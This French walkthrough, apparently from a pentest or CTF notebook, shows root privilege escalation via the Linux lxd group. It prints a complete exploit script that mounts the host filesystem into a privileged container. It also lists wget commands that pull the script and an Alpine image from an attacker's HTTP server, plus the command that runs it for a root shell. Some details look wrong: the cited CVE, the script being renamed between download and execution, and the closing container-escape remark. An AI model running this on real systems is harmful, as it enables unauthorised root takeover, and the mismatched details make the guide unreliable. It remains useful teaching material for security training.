---
icon: users
---

# Groupe utilisateur (lxd) - Élévation de privilèges Linux

### LXD Exploitation:

**Identification de l'appartenance de l'utilisateur `ash` au groupe `lxd`** :

En vérifiant les groupes auxquels l'utilisateur `ash` appartient, on remarque qu'il fait partie du groupe `lxd`, ce qui permet d'exploiter LXC pour obtenir des privilèges root.

<figure><img src="../../.gitbook/assets/image (2387).png" alt=""><figcaption></figcaption></figure>

**Téléchargement et préparation de l'exploit** :

Utilisez `searchsploit` pour obtenir le script d'exploitation correspondant à la vulnérabilité LXC (CVE-2020-16941)

<figure><img src="../../.gitbook/assets/{FE887AA8-8542-4A4A-A1DA-D821C4ADA147}.png" alt="" width="563"><figcaption></figcaption></figure>

Ce script permet d'exploiter la vulnérabilité LXC pour exécuter des commandes avec des privilèges élevés.

**Contenu du script d'exploitation (46978.sh)** :

<pre class="language-bash"><code class="lang-bash">#!/usr/bin/env bash

<strong>function helpPanel(){
</strong>  echo -e "\nUsage:"
  echo -e "\t[-f] Filename (.tar.gz alpine file)"
  echo -e "\t[-h] Show this help panel\n"
  exit 1
}

function createContainer(){
  lxc image import $filename --alias alpine &#x26;&#x26; lxd init --auto
  echo -e "[*] Listing images...\n" &#x26;&#x26; lxc image list
  lxc init alpine privesc -c security.privileged=true
  lxc config device add privesc giveMeRoot disk source=/ path=/mnt/root recursive=true
  lxc start privesc
  lxc exec privesc sh
  cleanup
}

function cleanup(){
  echo -en "\n[*] Removing container..."
  lxc stop privesc &#x26;&#x26; lxc delete privesc &#x26;&#x26; lxc image delete alpine
  echo " [√]"
}

set -o nounset
set -o errexit

declare -i parameter_enable=0; while getopts ":f:h:" arg; do
  case $arg in
    f) filename=$OPTARG &#x26;&#x26; let parameter_enable+=1;;
    h) helpPanel;;
  esac
done

if [ $parameter_enable -ne 1 ]; then
  helpPanel
else
  createContainer
fi
</code></pre>

* Le script permet de créer un conteneur LXC avec des privilèges élevés, ce qui nous permet d'obtenir un accès root sur la machine cible.

**Téléchargement du fichier d'image Alpine et du script:**

Clonez le repository contenant les fichiers nécessaires à l'exploitation et transférez-les à votre machine via un serveur HTTP local.

```bash
git clone https://github.com/saghul/lxd-alpine-builder
```

Démarrez un serveur HTTP local pour servir le fichier et le script

```bash
python3 -m http.server 80
```

Sur votre machine cible, téléchargez le script et le fichier d'image :

```bash
cd /tmp
wget http://10.10.14.7/46978.sh
wget http://10.10.14.7/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../.gitbook/assets/{1C54AE33-E047-4798-8C04-ACDA4DDA239B}.png" alt=""><figcaption></figcaption></figure>

**Mise à jour du PATH** :

Adaptez le `PATH` pour s'assurer que les commandes LXC sont correctement interprétées.

```bash
export PATH=/home/jordan/.local/bin:/snap/bin:/usr/sandbox:/opt/nvim-linux64/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/usr/share/games:/usr/local/sbin:/usr/sbin:/sbin:/opt/kitty/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/home/jordan/.fzf/bin:/usr/local/bin
```

**Exécution du script d'exploitation**

Exécutez le script avec le fichier d'image Alpine téléchargé pour exploiter la vulnérabilité et obtenir un shell root :

```bash
./lxd.sh -f alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../.gitbook/assets/{40FA85B2-C6C6-42B7-BA8B-3E519C7A01F9}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2388).png" alt=""><figcaption></figcaption></figure>

Pour sortir du conteneur, il suffit de se rendre dans le répertoire `/mnt/root`.
